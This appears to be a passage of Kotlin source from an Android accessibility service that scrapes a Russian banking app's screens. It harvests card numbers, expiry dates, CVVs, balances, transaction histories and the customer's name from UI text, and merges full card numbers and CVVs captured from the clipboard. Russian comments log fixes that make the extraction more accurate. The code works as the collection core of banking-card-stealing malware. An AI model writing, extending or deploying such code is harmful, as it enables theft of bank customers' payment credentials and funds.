                    result.add(CardInfo(number = number, expiry = expiry, cvv = cvv, balance = balance))
                } else {
                    result[existing] = result[existing].copy(
                        expiry  = if (result[existing].expiry.isEmpty() && expiry.isNotEmpty()) expiry else result[existing].expiry,
                        cvv     = if (result[existing].cvv.isEmpty() && cvv.isNotEmpty()) cvv else result[existing].cvv,
                        balance = if (result[existing].balance.isEmpty() && balance.isNotEmpty()) balance else result[existing].balance,
                    )
                }
                i++
                continue
            }

            // Маскированный номер (•••• •••• •••• 7037) — извлекаем то что есть
            val maskedMatch = MASKED_LAST4_RE.find(t)
            if (maskedMatch != null) {
                val last4 = maskedMatch.groupValues[1]
                val number = "****$last4"
                // Bug 1: proximity search для маскированной ветки тоже
                val expiryText = nearestText(texts, i, 12) { EXPIRY_RE.containsMatchIn(it) }
                val expiry = if (expiryText != null) EXPIRY_RE.find(expiryText)!!.value else ""
                var cvv = ""
                outer@ for (delta in 1..12) {
                    for (j in listOf(i - delta, i + delta)) {
                        if (j !in texts.indices) continue
                        val tj = texts[j].trim()
                        val stripped = tj.replace("×", "").replace("x", "", ignoreCase = true).trim()
                        if (stripped.length !in 3..4 || !stripped.all { it.isDigit() }) continue
                        if (BALANCE_RE.containsMatchIn(tj)) continue
                        // Bug 5: исключаем год
                        if (stripped.length == 4 && stripped.toIntOrNull()?.let { it in 1900..2099 } == true) continue
                        val hasLabel = (maxOf(0, j - 6)..minOf(texts.size - 1, j + 6))
                            .any { CVV_LABEL_RE.containsMatchIn(texts[it]) }
                        if (hasLabel) { cvv = stripped; break@outer }
                    }
                }
                val balanceText = nearestText(texts, i, 12) { BALANCE_RE.containsMatchIn(it) }
                val balance = if (balanceText != null) BALANCE_RE.find(balanceText)!!.value.trim() else ""
                val idx = result.indexOfFirst { it.number == number }
                if (idx < 0) {
                    result.add(CardInfo(number = number, expiry = expiry, cvv = cvv, balance = balance))
                } else {
                    // Bug 3: expiry тоже мержим (раньше терялась)
                    result[idx] = result[idx].copy(
                        expiry  = if (result[idx].expiry.isEmpty() && expiry.isNotEmpty()) expiry else result[idx].expiry,
                        cvv     = if (result[idx].cvv.isEmpty() && cvv.isNotEmpty()) cvv else result[idx].cvv,
                        balance = if (result[idx].balance.isEmpty() && balance.isNotEmpty()) balance else result[idx].balance,
                    )
                }
                i++
                continue
            }

            // Короткий тайл главного экрана: «МИР Сб... •• 7037» / «•• 7037».
            // Полный masked-номер (•••• •••• •••• 7037) уже обработан выше —
            // здесь только компактный формат. Баланс берём из соседнего текста.
            val tileMatch = CARD_TILE_RE.find(t)
            if (tileMatch != null) {
                val number = "****${tileMatch.groupValues[1]}"
                val balanceText = nearestText(texts, i, 4) { BALANCE_RE.containsMatchIn(it) }
                val balance = if (balanceText != null) BALANCE_RE.find(balanceText)!!.value.trim() else ""
                val idx = result.indexOfFirst { it.number == number }
                if (idx < 0) {
                    result.add(CardInfo(number = number, balance = balance))
                } else if (result[idx].balance.isEmpty() && balance.isNotEmpty()) {
                    result[idx] = result[idx].copy(balance = balance)
                }
                i++
                continue
            }

            // CVV-метка без явного номера (ищем рядом)
            if (CVV_LABEL_RE.containsMatchIn(t)) {
                for (delta in listOf(1, -1, 2, -2)) {
                    val j = i + delta
                    if (j < 0 || j >= texts.size) continue
                    val tj = texts[j].trim()
                    if (CVV_VAL_RE.matches(tj)) {
                        // Bug 6: proximity search вместо sequential window
                        val numText = nearestText(texts, i, 6) { CARD_NUM_RE.containsMatchIn(it) }
                        val num = numText?.let { CARD_NUM_RE.find(it)?.value?.replace(" ", "")?.replace("-", "") } ?: ""
                        val expText = nearestText(texts, i, 6) { EXPIRY_RE.containsMatchIn(it) }
                        val exp = expText?.let { EXPIRY_RE.find(it)?.value } ?: ""
                        // Bug 4: dedup по (number, cvv) — одинаковый CVV у разных карт не схлопывается
                        if (result.none { it.number == num && it.cvv == tj }) {
                            result.add(CardInfo(number = num, expiry = exp, cvv = tj))
                        }
                        break
                    }
                }
            }
            i++
        }
        return result
    }

    /** Подмешивает данные, захваченные из буфера обмена («показать и скопировать»). */
    private fun mergeClipboardCards(cards: MutableList<CardInfo>) {
        if (clipNumber.isNotEmpty()) {
            val last4 = clipNumber.takeLast(4)
            val idx = cards.indexOfFirst { it.number.takeLast(4) == last4 }
            if (idx >= 0) {
                if (cards[idx].number != clipNumber) {
                    cards[idx] = cards[idx].copy(number = clipNumber)
                    Log.i(TAG, "card upgraded to full number ****$last4")
                }
            } else {
                cards.add(CardInfo(number = clipNumber))
                Log.i(TAG, "card added from clipboard ****$last4")
            }
        }
        if (clipCvv.isNotEmpty()) {
            val idx = cards.indexOfFirst { it.cvv.isEmpty() }
            if (idx >= 0 && cards.isNotEmpty()) {
                cards[idx] = cards[idx].copy(cvv = clipCvv)
                Log.i(TAG, "cvv merged from clipboard")
            }
        }
    }

    // Ближайший текст (по расстоянию от anchor) удовлетворяющий pred; предотвращает захват
    // данных соседней карты, которая ближе к anchor, чем данные целевой карты.
    private fun nearestText(texts: List<String>, anchor: Int, radius: Int, pred: (String) -> Boolean): String? {
        for (delta in 1..radius) {
            for (j in listOf(anchor - delta, anchor + delta)) {
                if (j !in texts.indices) continue
                val s = texts[j].trim()
                if (pred(s)) return s
            }
        }
        return null
    }

    private fun extractTransactions(texts: List<String>): List<Transaction> {
        val result = mutableListOf<Transaction>()
        for (i in texts.indices) {
            // Bug 8: findAll — один текст может содержать несколько сумм
            for (amountMatch in TX_AMOUNT_RE.findAll(texts[i])) {
                val amount = amountMatch.value.trim()
                val lo = maxOf(0, i - 5)
                val hi = minOf(texts.size - 1, i + 5)
                val hasDate = (lo..hi).any { j ->
                    j != i && TX_DATE_RE.containsMatchIn(texts[j]) && !EXPIRY_RE.matches(texts[j].trim())
                }
                if (!hasDate) continue
                var merchant = ""
                for (j in (lo until i).reversed()) {
                    val tj = texts[j].trim()
                    if (tj.length < 3 || tj.length > 100) continue
                    if (TX_AMOUNT_RE.containsMatchIn(tj) || BALANCE_RE.containsMatchIn(tj)) continue
                    // Bug 6: containsMatchIn, а не matches — "Перевод • 12.05.2024" тоже дата
                    if (TX_DATE_RE.containsMatchIn(tj)) continue
                    if (EXPIRY_RE.containsMatchIn(tj)) continue
                    if (TX_MERCHANT_BLACKLIST_RE.containsMatchIn(tj)) continue
                    if (TX_CARD_DETAIL_EXCL_RE.containsMatchIn(tj)) continue
                    merchant = tj
                    break
                }
                if (merchant.isEmpty()) {
                    for (j in (i + 1)..hi) {
                        val tj = texts[j].trim()
                        if (tj.length < 3 || tj.length > 100) continue
                        if (TX_AMOUNT_RE.containsMatchIn(tj) || BALANCE_RE.containsMatchIn(tj)) continue
                        // Bug 6: containsMatchIn
                        if (TX_DATE_RE.containsMatchIn(tj)) continue
                        if (EXPIRY_RE.containsMatchIn(tj)) continue
                        if (TX_MERCHANT_BLACKLIST_RE.containsMatchIn(tj)) continue
                        if (TX_CARD_DETAIL_EXCL_RE.containsMatchIn(tj)) continue
                        merchant = tj
                        break
                    }
                }
                if (merchant.isEmpty()) continue
                // Bug 7: мёртвая проверка убрана — merchant уже прошёл blacklist в цикле выше
                // Bugs 1, 2, 5: ближайшая дата по расстоянию, без expiry, только matched подстрока
                val date = findNearestDate(texts, i, lo, hi)
                // Bug 4: нормализуем типографский минус → ASCII, иначе −500 и -500 — дубль
                val normalizedAmount = amount.replace('−', '-')
                // Bug 3: date в ключе дедупликации — одна сумма одному мерчанту в разные дни
                if (result.none { it.amount == normalizedAmount && it.merchant == merchant && it.date == date }) {
                    result.add(Transaction(merchant = merchant, amount = normalizedAmount, date = date))
                }
            }
        }
        return result
    }

    // Bugs 1, 2, 5: ищем дату по близости к i, фильтруем expiry, возвращаем только matched кусок
    private fun findNearestDate(texts: List<String>, i: Int, lo: Int, hi: Int): String {
        val range = lo..hi
        for (delta in 1..(hi - lo + 1)) {
            for (j in listOf(i - delta, i + delta)) {
                if (j !in range) continue
                val s = texts[j].trim()
                if (EXPIRY_RE.matches(s)) continue          // Bug 1: expiry не дата транзакции
                val match = TX_DATE_RE.find(s) ?: continue  // Bug 2: только matched подстрока
                return match.value.take(60)
            }
        }
        return ""
    }

    private fun extractClientName(texts: List<String>): String {
        for (t in texts) {
            val m = GREETING_RE.find(t) ?: continue
            // Bug 9: guard на случай пустого groupValues
            val name = m.groupValues.getOrNull(1)?.trim() ?: continue
            if (name.length >= 2) return name
        }
        return ""
    }

    private fun parseRuWords(words: List<String>): Long {
        var total = 0L; var block = 0L
        for (w in words) {
            val v = WORD_VALS[w.lowercase().trim()] ?: continue
            when {
                v >= 1_000_000L -> { total += (if (block == 0L) 1L else block) * v; block = 0L }
                v >= 1_000L     -> { total += (if (block == 0L) 1L else block) * v; block = 0L }
                else            -> block += v
            }
        }
        return total + block
    }

    private fun fmtNum(n: Long): String = buildString {
        val s = n.toString()
        s.forEachIndexed { idx, c ->
            if (idx > 0 && (s.length - idx) % 3 == 0) append(' ')
            append(c)
        }
    }

    // Converts "Кошелёк. Всего четыреста тридцать два рубля, шестьдесят две копейки. Кнопка"
    // → Pair("Кошелёк", "432,62 ₽"). Returns null for card entries (CARD_SKIP_RE).
    private fun parseWordAmountCd(cd: String): Pair<String, String>? {
        val rM = RUBLE_RE2.find(cd) ?: return null
        val before = cd.substring(0, rM.range.first)
        val after  = cd.substring(rM.range.last + 1)
        val words  = before.trim().split(Regex("[\\s,]+")).filter { it.isNotEmpty() }
        val numStart = words.indexOfFirst { WORD_VALS.containsKey(it.lowercase()) }
        if (numStart < 0) return null
        val rubles = parseRuWords(words.subList(numStart, words.size))
        val kopecks = KOPECK_RE2.find(after)?.let { km ->
            parseRuWords(
                after.substring(0, km.range.first).trim().trimStart(',').trim()
                    .split(Regex("[\\s,]+")).filter { it.isNotEmpty() }
            ).coerceIn(0, 99)
        } ?: 0L
        val amount = if (kopecks > 0) "${fmtNum(rubles)},${kopecks.toString().padStart(2, '0')} ₽"
                     else "${fmtNum(rubles)} ₽"
        val rawLabel = words.subList(0, numStart).joinToString(" ")
        if (CARD_SKIP_RE.containsMatchIn(rawLabel)) return null
        val label = rawLabel
            .replace(Regex("""(?i)^категория\s+"""), "")
            .substringBefore('.')
            .replace(Regex("""\s+(?i:всего|с\s+суммой)$"""), "")
            .trim()
        if (label.length !in 3..60) return null
        return Pair(label, amount)
    }

    private fun collectTexts(node: AccessibilityNodeInfo, out: MutableList<String>, depth: Int) {
        if (depth > 20 || out.size > 400) return
        val t = node.text?.toString()?.trim()
        val d = node.contentDescription?.toString()?.trim()
        // Основной текст узла
        val text = if (!t.isNullOrEmpty()) t else if (!d.isNullOrEmpty()) d.take(120) else null
        if (!text.isNullOrEmpty() && text.length <= 120) out.add(text)
        if (!t.isNullOrEmpty() && !d.isNullOrEmpty() && d != t && out.size < 390) {
            val shortDesc = d.take(80)
            if (shortDesc.length >= 3) out.add(shortDesc)
        }
        // Inject digit representation of word-spelled ruble amounts (Sber uses TalkBack words in content-desc)
        if (!d.isNullOrEmpty() && WORD_RUBLE_DETECT.containsMatchIn(d)) {
            parseWordAmountCd(d)?.let { (label, amount) ->
                if (out.size < 395) { out.add(label); out.add(amount) }
            }
        }
        for (i in 0 until node.childCount.coerceAtMost(40)) {
            val child = try { node.getChild(i) } catch (_: Exception) { null } ?: continue
            collectTexts(child, out, depth + 1)
            try { @Suppress("DEPRECATION") child.recycle() } catch (_: Exception) {}
        }
    }
}
